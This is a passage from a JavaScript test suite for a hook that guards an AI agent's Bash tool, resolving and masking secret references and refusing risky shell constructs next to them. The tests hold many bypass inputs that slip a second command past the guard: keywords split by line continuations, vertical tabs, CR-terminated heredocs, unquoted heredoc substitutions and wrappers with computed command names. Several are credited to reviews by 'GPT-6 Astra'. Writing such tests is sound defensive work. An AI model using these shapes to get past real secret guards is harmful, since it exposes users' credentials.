  assert.equal(tokens.size, issued.size, `${issued.size - tokens.size} values share a token`);
  const wrong = [...issued].filter(([value, token]) => vault.knownTokens().get(token)?.value !== value);
  assert.deepEqual(wrong.slice(0, 5), [], `${wrong.length} tokens do not rehydrate to their own value`);
  for (const token of tokens) assert.match(token, /^secret:environment#[a-f0-9]{6}$/, 'a token left the documented shape');
});
// The allow-list (round 11): beside our forms, only simple commands with literal command names.
const V42_REFUSED = [
  'for i in 1; do printf %s FORM; done', 'while false; do :; done; printf %s FORM', 'until true; do :; done; printf %s FORM', 'if true; then printf %s FORM; fi',
  'case x in x) printf %s FORM;; esac', 'select x in a; do printf %s FORM; done', 'f() { printf %s FORM; }; f', 'function f { printf %s FORM; }; f',
  '( printf %s FORM )', '{ printf %s FORM; }', 'printf %s FORM |& cat', 'echo "$(date)" FORM', 'echo $(date) FORM', 'cat <(echo) FORM',
  'echo "$((1+2))" FORM', '[[ -n x ]] && printf %s FORM', '(( 1 )) && printf %s FORM', 'a=(x y); printf %s FORM', 'declare -a a=(x y); printf %s FORM',
  '[[\n -n "$HOME"\n]]; printf %s FORM', '((1<<2)); printf %s FORM', 'coproc printf %s FORM', 'time printf %s FORM', '! printf %s FORM',
  'printf %s $HOME FORM', 'printf %s ${HOME} FORM', 'printf %s "${HOME:-x}" FORM', 'printf %s "${HOME#x}" FORM', 'printf %s "${HOME%x}" FORM',
  'printf %s "${HOME/x/y}" FORM', 'printf %s "${HOME^}" FORM', 'printf %s "${HOME,}" FORM', 'printf %s "${!HOME}" FORM', 'printf %s "${HOME@Q}" FORM',
  'printf %s "${#HOME}" FORM', 'printf %s "$1" FORM', 'printf %s "$@" FORM', 'printf %s *.md FORM', 'printf %s {a,b} FORM', 'printf %s FORM > "$OUT"',
  'cat <<A <<B\nx\nA\ny\nB\nprintf %s FORM', 'cat <<"E F"\nx\nE F\nprintf %s FORM', 'eval printf %s FORM', 'source /dev/null; printf %s FORM',
  '. /dev/null; printf %s FORM', 'printf %s FORM;; true', '"$CMD" FORM', 'timeout $T printf %s FORM', "find . -exec '{}/printf' %s FORM \\;",
  'find . -maxdepth 0 -exec {} FORM \\;', 'echo x | xargs -I R R FORM', 'echo "$(op read \'op://vault/item/v42\') $(date)" FORM',
  // The literal op read form unquoted, outside an assignment: its output splits into fields.
  "printf %s $(op read 'op://vault/item/v42u') FORM", "timeout $(op read 'op://vault/item/v42t') printf %s FORM",
  // Round 12 (strict): an unquoted heredoc body with `$`, an expanded wrapper word, a tilde, an
  // argument-position assignment.
  'cat <<EOF\nhome ${HOME} and $USER\nEOF\nprintf %s FORM', 'echo "$x" | xargs printf %s FORM', 'timeout "$T" printf %s FORM', 'printf %s ~/v42 FORM', "export V42X=$(op read 'op://vault/item/v42x'); printf %s FORM",
  // An UNQUOTED heredoc body runs its substitutions: beside our forms that is a command position.
  'cat <<EOF\n$("$CMD" "$VERB")\nEOF\nprintf %s FORM', 'cat <<EOF\n${Y:-$(date)}\nEOF\nprintf %s FORM', 'cat <<EOF\n$((1+2))\nEOF\nprintf %s FORM',
];
const V42_ALLOWED = [
  'printf %s FORM', 'true; printf %s FORM', 'true && printf %s FORM', 'false || printf %s FORM', 'printf %s FORM | cat', 'printf %s FORM &',
  'sleep 0 & printf %s FORM', 'true\nprintf %s FORM', 'printf %s FORM > /tmp/v42-out 2>&1', 'printf %s FORM 2>/dev/null >> /tmp/v42-log',
  'printf %s FORM <<< literal', 'A=1 B="$x" printf %s FORM', 'printf %s "$HOME" "${HOME}" "a $HOME b" \'$HOME\' FORM', 'printf %s FORM # a note',
  'cat > /tmp/v42 <<\'EOF\'\nbody $HOME\nEOF\nprintf %s FORM', 'cat <<EOF | printf %s FORM\nbody\nEOF', '[ -n "$X" ] && printf %s FORM',
  'cat <<EOF\nplain body, no expansion\nEOF\nprintf %s FORM', 'cat <<\'EOF\'\n$(date) stays text in a quoted body\nEOF\nprintf %s FORM',
  'test -n "$Y" && curl -u FORM "$URL"', 'command -v "$tool" >/dev/null && printf %s FORM', 'exec printf %s FORM', 'timeout 30 curl "$URL" -u FORM',
  'env -i PATH=/usr/bin printf %s FORM', 'sudo -u app printf %s FORM', "find . -name '*.js' -exec grep -l x {} + ; printf %s FORM",
  'export V42=FORM', 'printf "%s\\n" "cost: \\$5" FORM',
  // The documented literal form inside a substitution stays accepted: double-quoted, or as the value of
  // an assignment PREFIX (round 12: `export V=$(...)` is an argument, refused).
  "V42B=$(op read 'op://vault/item/v42b'); printf %s FORM", "curl -H \"Authorization: Bearer $(op read 'op://vault/item/v42c')\" -u FORM \"$URL\"",
];
await test('V42 beside our forms only the allow-list grammar runs; without our forms every command passes byte-identical', async () => {
  const run = async (command) => {
    const spawned = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) spawned.push(argv); return $.process.run(argv, init); } } };
    let received;
    const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    return { result, received, spawned };
  };
  const ran = [];
  for (const shape of V42_REFUSED) {
    const command = shape.replaceAll('FORM', 'secret:file:/tmp/wt-env/GH_TOKEN');
    const { result, received } = await run(command);
    if (received !== undefined || !/refused/i.test(result?.deny ?? '')) ran.push(JSON.stringify(command));
  }
  assert.deepEqual(ran, [], 'a command outside the allow-list ran beside our form');
  // A refusal says what to rewrite, by construct, and restates the grammar.
  for (const [shape, named] of [
    ['printf %s "${HOME:-x}" FORM', /\$\{\.\.\.\} expansion with an operator/], ['printf %s $HOME FORM', /unquoted parameter \(write "\$NAME"\)/],
    ['for i in 1; do printf %s FORM; done', /shell keyword `for`/], ['echo "$(date)" FORM', /substitution/], ['printf %s *.md FORM', /unquoted glob/],
    ['cat <<EOF\n$(date)\nEOF\nprintf %s FORM', /quote the delimiter/],
  ]) {
    const { result } = await run(shape.replaceAll('FORM', 'secret:file:/tmp/wt-env/GH_TOKEN'));
    assert.match(result?.deny ?? '', named, `the refusal does not name the construct: ${shape}`);
    assert.match(result?.deny ?? '', /simple commands with literal command names/, `the refusal does not state the grammar: ${shape}`);
  }
  const refused = [];
  for (const shape of V42_ALLOWED) {
    const command = shape.replaceAll('FORM', 'secret:file:/tmp/wt-env/GH_TOKEN');
    const { result, received } = await run(command);
    if (result?.deny || received === undefined) refused.push(`${JSON.stringify(command)} -> ${result?.deny}`);
  }
  assert.deepEqual(refused, [], 'a command inside the allow-list was refused');
  // WITHOUT our forms: byte-identical, never refused, never an op call - the same shapes, the command
  // positions of V31/V38 with a computed name, and ordinary shell of every kind.
  const ordinary = [
    // (a documented `op read` substitution IS one of our forms: it is replaced by ordinary text here)
    ...[...V42_REFUSED, ...V42_ALLOWED].map((shape) => shape.replaceAll('FORM', 'plain-text').replace(/\$\(op read '[^']*'\)/g, '$(date)')),
    'declare -a a=(x y); printf %s x', '[[\n -n "$HOME"\n]]; printf %s x', '((1<<2)); printf %s x', 'x=$((1<<3)); echo "$x"',
    'for f in *.md; do wc -l "$f"; done', 'case "$1" in -h) usage;; *) run "$@";; esac', 'f() { local x=${1:-y}; echo "${x^^}"; }; f',
    'while IFS= read -r line; do echo "${line#prefix}"; done < /tmp/in', 'coproc cat; echo hi >&"${COPROC[1]}"', 'select x in a b; do break; done',
    'echo `date` $(date) $((1+1)) ${HOME} ${#PATH} ${!HOME} "$@" $*', 'cat <<A <<B\nx\nA\ny\nB', 'cat <<\'\'\nx\n\n', "cat <<$'E'\nx\nE",
    'eval "$CMD"; source ./env.sh; . ./env.sh', 'exec 3>&1; exec >/dev/null', 'sudo "$CMD" read "$REF"', 'env "$C" "$@"', 'timeout $T "$CMD"',
    "find . -exec '{}/printf' %s \\;", 'xargs -I{} {} < /tmp/in', 'echo op read foo', 'rg "$pattern" read', 'npm --prefix "$dir" run build',
    "printf %s $'a\\tb'", 'ls {a,b}.txt *.md ~/x', 'a=(1 2 3); echo "${a[@]}" "${#a[@]}"', 'trap "echo done" EXIT; alias ll="ls -l"',
  ];
  const changed = [];
  for (const command of ordinary) {
    const { result, received, spawned } = await run(command);
    if (result?.deny || received !== command || spawned.length) changed.push(`${JSON.stringify(command)} -> ${result?.deny ?? (spawned.length ? 'op spawned' : 'rewritten')}`);
  }
  assert.deepEqual(changed, [], 'a command without our forms was not passed through byte-identical');
});
await test('V43 the verify10 bypasses and masking failures are closed', async () => {
  // GPT-6 Astra at ca950a58. Each input is refused beside our form, or - for rotation and NUL - never
  // lets a value the vault does not hold reach the output.
  testEnv.set('WT_V43_X', 'wt-v43-value');
  // Each value readable and each reference fresh, so a refusal can only come from the grammar.
  testEnv.set('DEST', '/tmp/v43-dest');
  const form = 'secret:file:/tmp/wt-env/WT_V43_X';
  const failures = [];
  const refusedInputs = [
    `exec -ca label "$CMD" %s ${form}`,
    `timeout "$T" 1 "$CMD" %s MARK; printf %s ${form}`,
    `find /usr/bin/printf "$ACTION" "$CMD" %s MARK \\; ; printf %s ${form}`,
    `cat <<EOF\n$\\\n(printf MARK)\nEOF\nprintf %s ${form}`,
    `printf %s A=$(op read ${'op:/'}/vault/item/v43-h3)`,
    `${form} %s MARK`,
    `printf %s ${form} > secret:file:/tmp/wt-env/DEST`,
    `printf %s ~ ${form}`,
  ];
  for (const command of refusedInputs) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    if (received !== undefined || !/beside a secret reference/.test(result?.deny ?? '')) failures.push(`H1-4 ${received !== undefined ? 'executed' : `refused for another reason (${result?.deny?.slice(47, 140)})`}: ${JSON.stringify(command)}`);
  }
  // M5: a value bash cannot carry (a NUL byte) would be altered by the binding and escape the vault.
  setFile('/tmp/v43-nul', 'v43-short-pass\0');
  let nulReceived;
  const nul = await bash($, { tool: 'Bash', command: 'printf %s secret:file:/tmp/v43-nul' }, async (event) => { nulReceived = event.command; return { text: 'v43-short-pass' }; });
  if (nulReceived !== undefined || !/refused/i.test(nul?.deny ?? '')) failures.push('M5 a value holding a NUL byte was bound into a command');
  // The same for a value the encoder would alter: an unpaired UTF-16 surrogate becomes U+FFFD.
  testEnv.set('WT_V43_LONE', 'v43-lone-\uD800-surrogate');
  let loneReceived;
  const lone = await bash($, { tool: 'Bash', command: 'printf %s secret:file:/tmp/wt-env/WT_V43_LONE' }, async (event) => { loneReceived = event.command; return { text: 'x' }; });
  if (loneReceived !== undefined || !/refused/i.test(lone?.deny ?? '')) failures.push('M5 a value holding an unpaired surrogate was bound into a command');
  // H6: the value the guard prefetched and masks must be the value the command uses. A second `op read`
  // at run time can return a rotated value no mask knows.
  let directory;
  try { directory = mkdtempSync(join(tmpdir(), 'wt-secret-guard-v43-')); } catch (error) {
    if (['EACCES', 'EROFS', 'ENOENT'].includes(error?.code)) throw new SkipTest(`writable temporary directory unavailable (${error.code})`);
    throw error;
  }
  try {
    writeFileSync(join(directory, 'op'), '#!/bin/sh\nprintf "%s\\n" v43-new-rotated\n', { mode: 0o755 });
    const runtime = { ...$, process: { run: async (argv, init) => (/^op(?:\.exe)?$/.test(argv[0]) ? { exitCode: 0, stdout: 'v43-old-rotated\n' } : $.process.run(argv, init)) } };
    const execute = (command) => spawnSync('bash', ['-c', command], { encoding: 'utf8', env: bashEnvironment(directory) }).stdout;
    for (const [command, printed] of [
      [`printf %s ${'op:/'}/vault/item/v43`, 'v43-old-rotated'],
      [`op read '${'op:/'}/vault/item/v43b'`, 'v43-old-rotated\n'],
      [`op read -n '${'op:/'}/vault/item/v43c'`, 'v43-old-rotated'],
      [`printf '[%s]' "$(op read '${'op:/'}/vault/item/v43d')"`, '[v43-old-rotated]'],
    ]) {
      let rewritten;
      const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { rewritten = event.command; const out = execute(event.command); return { result: { stdout: out, stderr: '' }, text: out }; });
      if (result?.deny) { failures.push(`H6 refused: ${command} -> ${result.deny}`); continue; }
      if (result.text.includes('v43-new-rotated')) failures.push(`H6 a rotated value the guard never prefetched reached the output: ${command}`);
      if (result.text.includes('v43-old-rotated')) failures.push(`H6 the prefetched value reached the output raw: ${command}`);
      if (execute(rewritten) !== printed) failures.push(`H6 the command did not use the prefetched value with op read's output contract: ${command} -> ${JSON.stringify(execute(rewritten))}`);
    }
    // Flags whose output the guard cannot reproduce are refused rather than run against a second read.
    for (const command of [`op read -o /tmp/v43-out '${'op:/'}/vault/item/v43e'`, `op read --format json '${'op:/'}/vault/item/v43f'`, `op read --encoding base64 '${'op:/'}/vault/item/v43g'`]) {
      const result = await bash(runtime, { tool: 'Bash', command }, async () => ({ text: 'ok' }));
      if (!/refused/i.test(result?.deny ?? '')) failures.push(`H6 an op read flag the guard cannot reproduce was accepted: ${command}`);
    }
  } finally { rmSync(directory, { recursive: true, force: true }); }
  // M7: only `op read` is our form: `op inject` / `op run` without a reference pass untouched.
  for (const command of ['for x in a; do echo op inject; done', 'if true; then op run -- true; fi', 'op run -- env | head -1']) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    if (result?.deny || received !== command) failures.push(`M7 a reference-free op inject/run was refused or rewritten: ${command} -> ${result?.deny}`);
  }
  assert.deepEqual(failures, [], 'verify10 findings remain');
});
await test('V44 beside our forms a word whose role or expansion is uncertain is refused', async () => {
  const form = 'secret:file:/tmp/wt-env/GH_TOKEN';
  const refused = [];
  // Every word from a wrapper up to and including its command is literal, with no expansion at all.
  for (const [before, words] of [
    ['exec', ['-a "$N"', '-ca "$N"', '"$O"', '-cz']], ['command', ['"$O"', '-P']], ['env', ['A="$x"', '-u "$N"', '"$O"', 'A=~/x', 'A=*']],
    ['timeout', ['"$T"', '-k "$K" 5', '~', '5*']], ['sudo', ['-u "$U"', '-u ~app', '-g "$G"']], ['nice', ['-n "$N"']], ['stdbuf', ['-o "$M"']],
    ['xargs', ['-n "$N"', '-I "$R"']], ['chroot', ['"$ROOT"']], ['taskset', ['"$MASK"']], ['ionice', ['-c "$C"']],
  ]) {
    for (const word of words) refused.push(`${before === 'xargs' ? 'echo x | ' : ''}${before} ${word} ${before === 'timeout' && !/[0-9]\*?$/.test(word) ? '5 ' : ''}printf %s ${form}`);
  }
  // find: every word of the invocation.
  refused.push(`find "$DIR" -exec grep -l x {} + ; printf %s ${form}`, `find . -name "$P" -exec grep -l x {} + ; printf %s ${form}`, `find ~ -exec grep -l x {} + ; printf %s ${form}`);
  // Heredoc: an unquoted body holding any `$` or backtick.
  refused.push(`cat <<EOF\n$HOME\nEOF\nprintf %s ${form}`, `cat <<EOF\ncost \\$5\nEOF\nprintf %s ${form}`, `cat <<-EOF\n\t\${X}\nEOF\nprintf %s ${form}`);
  // An assignment is one only in the assignment-prefix position.
  refused.push(`printf %s A=$(op read '${'op:/'}/vault/item/v44') ${form}`, `export A=$(op read '${'op:/'}/vault/item/v44b'); printf %s ${form}`);
  // Our forms only as arguments; no tilde anywhere.
  refused.push(`${form}`, `env ${form} x`, `exec ${form}`, `printf %s x 2> ${form}`, `printf %s ${form} a=~`, `A=~/x printf %s ${form}`, `printf %s ~/x ${form}`);
  const ran = [];
  for (const command of refused) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    if (received !== undefined || !/refused/i.test(result?.deny ?? '')) ran.push(JSON.stringify(command));
  }
  assert.deepEqual(ran, [], 'a word with an uncertain role or expansion was accepted beside our form');
  const accepted = [
    `exec -ca label printf %s ${form}`, `exec -a label printf %s ${form}`, `command -p printf %s ${form}`, `env -i A=1 printf %s ${form}`,
    `timeout -k 1 5 printf %s ${form}`, `sudo -u app printf %s ${form}`, `find . -name '*.js' -exec grep -l x {} + ; printf %s ${form}`,
    `cat <<'EOF'\n$HOME $(date)\nEOF\nprintf %s ${form}`, `cat <<EOF\nplain body\nEOF\nprintf %s ${form}`, `A=$(op read '${'op:/'}/vault/item/v44c') printf %s ${form}`,
    `printf %s "A=$(op read '${'op:/'}/vault/item/v44d')" ${form}`, `export A="$(op read '${'op:/'}/vault/item/v44e')"; printf %s ${form}`,
    // (a `NAME_TOKEN=` prefix would trip the outbound environment-dump detector on the command text)
    `V44_REF=${form} printf %s x`, `printf %s "$HOME" ${form}`,
  ];
  const wrong = [];
  for (const command of accepted) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    if (result?.deny || received === undefined) wrong.push(`${JSON.stringify(command)} -> ${result?.deny}`);
  }
  assert.deepEqual(wrong, [], 'a strict allow-list shape was refused');
});
const V45_REF = (item) => `${'op:/'}/vault/item/${item}`;
await test('V45 the verify11 bypasses and masking failures are closed', async () => {
  // GPT-6 Astra at f98cf712. Every input collected, so one red shows them all.
  testEnv.set('WT_V45_X', 'wt-v45-value');
  const form = 'secret:file:/tmp/wt-env/WT_V45_X';
  const failures = [];
  const hook = async (command, runtime = $, output = 'ok') => {
    let received;
    const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { received = event.command; return typeof output === 'function' ? output(event.command) : { text: output }; });
    return { result, received };
  };
  for (const [finding, command] of [
    ['H1', `ti\\\nme -p "$CMD" %s ${form}`], ['H1', `i\\\nf true; then printf %s ${form}; fi`], ['H1', `f\\\nor x in a; do printf %s ${form}; done`],
    ['H1', `co\\\nproc printf %s ${form}`], ['H2', `printf %s "$[A]" ${form}`], ['H2', `"$[1+2]" %s ${form}`],
    ['H3', `printf %s --kill-after=1 | xargs -I R timeout R 1 "$CMD" %s ${form}`], ['H4', `cat <<EOF\r\nEOF\nprintf %s ${form}\nEOF\r`],
  ]) {
    const { result, received } = await hook(command);
    if (received !== undefined || !/beside a secret reference|which this guard does not decode/.test(result?.deny ?? '')) failures.push(`${finding} ${received !== undefined ? 'executed' : `refused for another reason (${result?.deny?.slice(47, 150)})`}: ${JSON.stringify(command)}`);
  }
  // H5: bash strips trailing newlines in a substitution; the stripped value must be masked too.
  {
    const runtime = { ...$, process: { run: async (argv, init) => (/^op(?:\.exe)?$/.test(argv[0]) ? { exitCode: 0, stdout: 'v45-newline-pass\n\n' } : $.process.run(argv, init)) } };
    const execute = (command) => { const out = spawnSync('bash', ['-c', command], { encoding: 'utf8', env: bashEnvironment() }).stdout; return { result: { stdout: out, stderr: '' }, text: out }; };
    const { result } = await hook(`printf %s "$(op read '${V45_REF('v45-h5')}')"`, runtime, execute);
    if (result?.deny) failures.push(`H5 refused: ${result.deny}`);
    else if (result.text.includes('v45-newline-pass')) failures.push('H5 a value with its trailing newlines stripped reached the output unmasked');
  }
  // M6: the literal words `op read` in a compound command with no reference are text.
  for (const command of ['for x in a; do echo op read foo; done', 'if true; then echo op read "$REF"; fi', 'case x in x) op read "$REF";; esac']) {
    const { result, received } = await hook(command);
    if (result?.deny || received !== command) failures.push(`M6 reference-free op read words were refused or rewritten: ${JSON.stringify(command)} -> ${result?.deny}`);
  }
  // M7: an issued token is never re-tokenised, even when its value is part of its own text, and a token
  // submitted back in a command rehydrates.
  {
    // (token kinds are letters and hyphens only - every token pattern expects that shape)
    const token = tokenize('vfortyfive', 'vfortyfive');
    const { scrub } = await import('./scrub.js');
    const scrubbed = scrub(`printf %s ${token}`, '').value;
    if (scrubbed !== `printf %s ${token}`) failures.push(`M7 scrubbing re-tokenised an issued token: ${scrubbed}`);
    const execute = (command) => { const out = spawnSync('bash', ['-c', command], { encoding: 'utf8', env: bashEnvironment() }).stdout; return { result: { stdout: out, stderr: '' }, text: out }; };
    const { result, received } = await hook(`printf '[%s]' ${token}`, $, execute);
    if (result?.deny || received === undefined) failures.push(`M7 a token submitted back was refused: ${result?.deny}`);
    else if (spawnSync('bash', ['-c', received], { encoding: 'utf8' }).stdout !== '[vfortyfive]') failures.push('M7 a token submitted back did not rehydrate');
    // Idempotence covers the TOKEN only: a span that overlaps a token-shaped run and extends past it
    // is clipped to the text outside, never dropped whole (round 13's first version dropped it, and
    // the c264f237 stream module then leaked a complete known value through V6).
    const tail = `v45-straddle-tail-${'q'.repeat(24)}`;
    tokenize('vfortyfive', `9f00aa-${tail}`);
    const straddled = scrub(`printf %s secret:env#9f00aa-${tail}`, '').value;
    if (straddled.includes(tail)) failures.push(`M7 a value straddling a token-shaped run was left unmasked: ${straddled}`);
    // A value no detector flags on its own, so only the known-value check can refuse it.
    tokenize('vfortyfive', '0b00aa ordinary words v45 outbound');
    const outbound = await classifyOutbound({ pluginRoot: async () => undefined, fsStat: async () => ({}) }, { tool: 'Write', file_path: '/tmp/v45-straddle.txt', content: 'note secret:env#0b00aa ordinary words v45 outbound' });
    if (!outbound.findings.some((finding) => finding.secret === '0b00aa ordinary words v45 outbound')) failures.push(`M7 a raw known value straddling a token-shaped run was not flagged outbound: ${JSON.stringify(outbound.findings)}`);
    const tokenOnly = await classifyOutbound({ pluginRoot: async () => undefined, fsStat: async () => ({}) }, { tool: 'Write', file_path: '/tmp/v45-token.txt', content: `note ${token}` });
    if (tokenOnly.findings.length) failures.push(`M7 an issued token alone was flagged outbound: ${JSON.stringify(tokenOnly.findings)}`);
  }
  // M8: options that change how op resolves are carried into the prefetch exactly, or refused.
  for (const command of [`op --config /tmp/v45-config --session s1 read '${V45_REF('v45-m8a')}'`, `op read --session s1 '${V45_REF('v45-m8b')}'`, `op --cache read '${V45_REF('v45-m8c')}'`, `op read --config=/tmp/c '${V45_REF('v45-m8d')}'`]) {
    const argvs = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) argvs.push(argv); return $.process.run(argv, init); } } };
    const { result } = await hook(command, runtime);
    const carried = argvs.length && ['--config', '--session', '--cache'].every((flag) => !command.includes(flag) || argvs[0].some((part) => part.startsWith(flag)));
    if (!result?.deny && !carried) failures.push(`M8 a resolution option was dropped from the prefetch: ${command} -> ${JSON.stringify(argvs[0])}`);
  }
  assert.deepEqual(failures, [], 'verify11 findings remain');
});
await test('V46 beside our forms: no continuation, no CR, no $[ ], keywords decoded, no xargs, idempotent tokens, newline variants masked', async () => {
  const form = 'secret:file:/tmp/wt-env/GH_TOKEN';
  const ran = [];
  for (const command of [
    `printf %s a\\\nb ${form}`, `printf %s "a\\\nb" ${form}`, `cat <<EOF\na\\\nb\nEOF\nprintf %s ${form}`, `printf %s ${form} \\\n  x`,
    `printf %s ${form}\r`, `printf '%s\r' ${form}`, `printf %s "\r" ${form}`, `printf %s $[1] ${form}`, `printf %s "a$[1]b" ${form}`,
    `"time" printf %s ${form}`, `\\if true; then :; fi; printf %s ${form}`, `"for" x; printf %s ${form}`,
    `echo x | xargs printf %s ${form}`, `echo x | xargs -r printf %s ${form}`, `printf %s ${form} | xargs echo`, `echo x | xargs -J % printf % ${form}`,
    `find . -maxdepth 0 -exec timeout {} 5 printf x \\; ; printf %s ${form}`, `find . -maxdepth 0 -exec env A={} printf x \\; ; printf %s ${form}`,
  ]) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    if (received !== undefined || !/refused/i.test(result?.deny ?? '')) ran.push(JSON.stringify(command));
  }
  assert.deepEqual(ran, [], 'a shape outside the strict allow-list ran beside our form');
  // A backslash-newline inside a QUOTED heredoc body is text, and stays accepted.
  let received;
  const quoted = `cat <<'EOF'\na\\\nb\nEOF\nprintf %s ${form}`;
  const result = await bash($, { tool: 'Bash', command: quoted }, async (event) => { received = event.command; return { text: 'ok' }; });
  assert.equal(result?.deny, undefined, `a continuation inside a quoted heredoc body was refused: ${result?.deny}`);
  assert.ok(received, 'a continuation inside a quoted heredoc body did not run');
  // Token-shaped text that is neither an issued token nor a known value nor a detection stays as written
  // (round 14: only ISSUED tokens are exempt; V47 locks a never-issued token-shaped known value).
  const { scrub } = await import('./scrub.js');
  for (const text of ['see secret:environment#a64479 here', 'secret:onepassword#abcdef', 'a secret:file#012345:rest']) assert.equal(scrub(text, '').value, text, `token-shaped text was rewritten: ${text}`);
  // Every bound value is registered with the variant a substitution produces: trailing newlines removed.
  setFile('/tmp/v46-trailing', 'v46-file-value\n\n\n');
  const vaultHas = (value) => [...testState().values()].some((entry) => entry.value === value);
  await bash($, { tool: 'Bash', command: 'printf %s secret:file:/tmp/v46-trailing' }, async () => ({ text: 'ok' }));
  assert.ok(vaultHas('v46-file-value\n\n\n') && vaultHas('v46-file-value'), 'a bound file value was not registered with its newline-stripped variant');
  testEnv.set('WT_V46_ENV', 'v46-env-value\n');
  await bash($, { tool: 'Bash', command: 'printf %s secret:file:/tmp/wt-env/WT_V46_ENV' }, async () => ({ text: 'ok' }));
  assert.ok(vaultHas('v46-env-value'), 'a bound env value was not registered with its newline-stripped variant');
  // --account is carried into the prefetch exactly.
  const argvs = [];
  const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) argvs.push(argv); return $.process.run(argv, init); } } };
  await bash(runtime, { tool: 'Bash', command: `op --account=team read '${V45_REF('v46-account')}'` }, async () => ({ text: 'ok' }));
  assert.deepEqual(argvs.at(-1), ['op', 'read', '--account', 'team', V45_REF('v46-account')], 'the account was not carried into the prefetch');
});
await test('V47 the verify12 bypasses and failures are closed', async () => {
  // GPT-6 Astra at 2618aa81. Every input collected, so one red shows them all.
  testEnv.set('WT_V47_X', 'review-marker');
  const form = 'secret:file:/tmp/wt-env/WT_V47_X';
  const failures = [];
  const hook = async (command, runtime = $, output = 'ok') => {
    let received;
    const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { received = event.command; return typeof output === 'function' ? output(event.command) : { text: output }; });
    return { result, received };
  };
  const execute = (command) => { const out = spawnSync('bash', ['-c', command], { encoding: 'utf8', env: bashEnvironment() }).stdout; return { result: { stdout: out, stderr: '' }, text: out }; };
  // 1 + 2: a vertical tab is not a blank to bash; beside our forms it is refused, in words and heredocs.
  for (const [finding, command] of [
    ['1', `printf %s ${form} x\u000b# "$(printf MARK)"`],
    ['2', `cat <<EOF\u000b\nEOF\nprintf %s ${form}\nEOF\u000b`],
    ['2', `cat <<EOF\u000b\nEOF\u000b\nprintf %s "$(printf MARK)" ${form}\nEOF`],
  ]) {
    const { result, received } = await hook(command, $, execute);
    if (received !== undefined) failures.push(`${finding} executed: ${JSON.stringify(command)} -> ${JSON.stringify(execute(received).text)}`);
    else if (!/refused/i.test(result?.deny ?? '')) failures.push(`${finding} not refused: ${JSON.stringify(command)}`);
  }
  // 3: a known value spelled like a token that was never issued is masked, and flagged outbound.
  {
    const value = 'secret:environment#a47c3e';
    testEnv.set('WT_V47_TOKENISH', value);
    const { result } = await hook('printf %s secret:file:/tmp/wt-env/WT_V47_TOKENISH', $, execute);
    if (result?.deny) failures.push(`3 refused: ${result.deny}`);
    else if (JSON.stringify(result).includes(value)) failures.push('3 a token-shaped known value that was never issued reached the output unmasked');
    const outbound = await classifyOutbound({ pluginRoot: async () => undefined, fsStat: async () => ({}) }, { tool: 'Write', file_path: '/tmp/v47-tokenish.txt', content: `note ${value}` });
    if (!outbound.findings.some((finding) => finding.secret === value)) failures.push(`3 a token-shaped known value that was never issued was not flagged outbound: ${JSON.stringify(outbound.findings)}`);
  }
  // 4: the reference-free path never throws on a name the lookup tables inherit.
  for (const command of ['toString --foo op read foo', 'constructor op read foo']) {
    try {
      const { result, received } = await hook(command);
      if (result?.deny || received !== command) failures.push(`4 a reference-free command was refused or rewritten: ${JSON.stringify(command)} -> ${result?.deny}`);
    } catch (error) { failures.push(`4 threw on ${JSON.stringify(command)}: ${error.name}`); }
  }
  // 5: the configured account applies to the literal op read form exactly as to a bare reference.
  {
    const argvs = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) argvs.push(argv); return $.process.run(argv, init); } } };
    configure({ opAccount: 'configured-team' });
    try {
      await hook(`op read '${V45_REF('v47-account-literal')}'`, runtime);
      await hook(`printf %s ${V45_REF('v47-account-bare')}`, runtime);
      await hook(`op read --account other-team '${V45_REF('v47-account-explicit')}'`, runtime);
    } finally { configure({}); }
    const find = (item) => argvs.find((argv) => argv.includes(V45_REF(item)));
    if (!find('v47-account-literal')?.includes('configured-team')) failures.push(`5 the configured account was not carried for the literal op read form: ${JSON.stringify(find('v47-account-literal'))}`);
    if (!find('v47-account-bare')?.includes('configured-team')) failures.push(`5 the configured account was not carried for a bare reference: ${JSON.stringify(find('v47-account-bare'))}`);
    if (!find('v47-account-explicit')?.includes('other-team') || find('v47-account-explicit')?.includes('configured-team')) failures.push(`5 an explicit --account did not win over the configured one: ${JSON.stringify(find('v47-account-explicit'))}`);
  }
  // 6: a prefetch whose op exit status is not 0 is a failure, whatever its stdout.
  {
    const runtime = { ...$, process: { run: async (argv, init) => (/^op(?:\.exe)?$/.test(argv[0]) ? { exitCode: 1, stdout: 'partial-failed-result\n' } : $.process.run(argv, init)) } };
    for (const command of [`op read '${V45_REF('v47-failure-literal')}'`, `printf %s ${V45_REF('v47-failure-bare')}`]) {
      const { result, received } = await hook(command, runtime, execute);
      if (received !== undefined) failures.push(`6 a failed prefetch was used: ${JSON.stringify(command)}`);
      else if (!/could not be prefetched/.test(result?.deny ?? '')) failures.push(`6 a failed prefetch was refused for another reason: ${result?.deny}`);
    }
    if (opValueFrom({ exitCode: 1, stdout: 'partial-failed-result\n' }) !== '') failures.push('6 opValueFrom returned a value for a non-zero exit');
  }
  assert.deepEqual(failures, [], 'verify12 findings remain');
});
// Every code point bash does not read as a blank but JavaScript's \s, a Unicode space class or a control
// class covers - plus every other control - beside our forms, in every position: refused. Without our
// forms the same bytes pass untouched.
const V48_CODE_POINTS = (() => {
  const points = [];
  for (let cp = 0; cp <= 0x10ffff; cp += 1) {
    if (cp >= 0xd800 && cp <= 0xdfff) continue;
    if ((cp >= 0x20 && cp <= 0x7e) || cp === 0x09 || cp === 0x0a) continue;
    const character = String.fromCodePoint(cp);
